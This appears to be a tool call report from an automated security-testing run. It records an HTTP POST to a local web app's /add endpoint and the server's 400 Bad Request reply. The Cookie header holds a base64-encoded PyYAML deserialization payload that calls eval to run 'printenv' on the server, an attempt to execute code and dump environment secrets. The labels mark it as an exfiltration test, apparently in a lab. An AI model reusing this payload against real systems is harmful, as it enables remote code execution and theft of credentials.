# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: post_add_eval_exfil_noredirect
- **Call ID**: 3JJFkQRwJJ5wdoOQ38ugb6dUlIW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: '\nCookie: bookmarks=LSAhIXB5dGhvbi9vYmplY3QvYXBwbHk6ZXZhbCBbIl9faW1wb3J0X18oJ29zJykucG9wZW4oJ3ByaW50ZW52JykucmVhZCgpIl0K; user=96ad785063674bd9a4ad7ec5febdc48e\nContent-Type: application/x-www-form-urlencoded\n'
https: auto
method: POST
post-params: name=normaltest&url=http://example.com
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32862/add
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32862/add)
[info] request packet (499 bytes):
POST /add HTTP/1.1
Host: 127.0.0.1:32862
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
\nCookie: bookmarks=LSAhIXB5dGhvbi9vYmplY3QvYXBwbHk6ZXZhbCBbIl9faW1wb3J0X18oJ29zJykucG9wZW4oJ3ByaW50ZW52JykucmVhZCgpIl0K; user=96ad785063674bd9a4ad7ec5febdc48e\nContent-Type: application/x-www-form-urlencoded\n
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

name=normaltest&url=http%3A%2F%2Fexample.com
[info] remote 127.0.0.1:32862 is open
[info] dns: 212ns, connect: 196.705µs, server: 817.789µs, total: 1.317975ms
[info] response: HTTP/1.1 400 Bad Request (body size: 342)
[info] request packet [size:499] saved to /home/djx/yakit-projects/temp/http-request-1433659848.txt
[info] response packet [size:524] saved to /home/djx/yakit-projects/temp/http-response-2327158910.txt
[info] response packet (524 bytes):
HTTP/1.1 400 Bad Request
Date: Fri, 04 Dec 2026 07:36:46 GMT
Server: Apache/2.4.67 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 342

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.67 (Debian) Server at 172.18.0.2 Port 80</address>
</body></html>

``````````

## STDERR

(empty)
